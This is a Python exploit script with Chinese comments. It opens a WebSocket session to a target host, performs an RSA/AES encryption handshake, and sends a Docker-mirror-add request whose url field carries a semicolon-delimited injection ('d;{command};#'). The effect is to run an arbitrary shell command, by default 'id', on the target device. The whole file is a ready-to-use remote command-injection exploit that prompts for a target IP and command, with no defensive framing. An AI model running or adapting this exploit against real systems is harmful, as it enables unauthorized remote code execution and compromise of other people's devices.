import websocket
import json
import time
import base64
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5, AES
from Crypto.Util.Padding import pad
from Crypto.Random import get_random_bytes

# --- 漏洞利用配置 ---
DEFAULT_CMD = "id" # 默认改为执行 id 查看权限

class TrimEncryptedExploit:
    def __init__(self, target_ip, target_port, command):
        self.target_url = f"ws://{target_ip}:{target_port}/websocket?type=main"
        self.command = command
        # --- 修改点：删掉了 https:// 下载地址，直接使用分号截断 ---
        # 使用 "localhost" 或者简单的字符 "a" 来规避格式检查
        self.exploit_url = f"d;{self.command};#"
        self.ws = None
        self.si = ""
        self.server_pub_key = ""
        self.step = 0

    def get_reqid(self):
        return str(int(time.time() * 100000))

    def create_encrypted_packet(self, inner_json_dict):
        try:
            aes_key = get_random_bytes(32)
            aes_iv = get_random_bytes(16)
            inner_data = json.dumps(inner_json_dict, separators=(',', ':')).encode('utf-8')
            cipher_aes = AES.new(aes_key, AES.MODE_CBC, aes_iv)
            encrypted_body = cipher_aes.encrypt(pad(inner_data, AES.block_size))
            rsa_key_obj = RSA.import_key(self.server_pub_key)
            cipher_rsa = PKCS1_v1_5.new(rsa_key_obj)
            encrypted_aes_key = cipher_rsa.encrypt(aes_key)

            wrapper = {
                "req": "encrypted",
                "iv": base64.b64encode(aes_iv).decode('utf-8'),
                "rsa": base64.b64encode(encrypted_aes_key).decode('utf-8'),
                "aes": base64.b64encode(encrypted_body).decode('utf-8')
            }
            return json.dumps(wrapper, separators=(',', ':'))
        except Exception as e:
            print(f"❌ 加密失败: {e}")
            return None

    def on_open(self, ws):
        print(f"[*] 已连接，正在握手...")
        # 此步骤是获取加密用的公钥，非下载文件
        payload = {"reqid": self.get_reqid(), "req": "util.crypto.getRSAPub"}
        ws.send(json.dumps(payload))
        self.step = 1

    def on_message(self, ws, message):
        try:
            data = json.loads(message[message.find('{'):]) if '{' in message else {}
            if self.step == 1 and "pub" in data:
                self.server_pub_key = data["pub"]
                self.si = str(data["si"])
                print(f"✅ 协议握手完成")
                self.send_exploit(ws)
                self.step = 2
                return
            if self.step == 2:
                print(f"[*] 服务器返回结果: {json.dumps(data, indent=2)}")
                ws.close()
        except Exception as e:
            print(f"❌ 解析异常: {e}")
            ws.close()

    def send_exploit(self, ws):
        print(f"[*] 正在发送纯指令 Payload...")
        inner_payload = {
            "req": "appcgi.dockermgr.systemMirrorAdd",
            "reqid": self.get_reqid(),
            "url": self.exploit_url, # 这里现在是 "localhost;id;#"
            "name": "Exploit",
            "si": self.si
        }
        packet = self.create_encrypted_packet(inner_payload)
        if packet:
            ws.send(packet)

    def run(self):
        self.ws = websocket.WebSocketApp(self.target_url, on_open=self.on_open, on_message=self.on_message)
        self.ws.run_forever()

if __name__ == "__main__":
    ip = input("目标 IP: ").strip()
    port = input("端口 (5666): ").strip() or "5666"
    cmd = input(f"指令 ({DEFAULT_CMD}): ").strip() or DEFAULT_CMD
    exploit = TrimEncryptedExploit(ip, port, cmd)
    exploit.run()
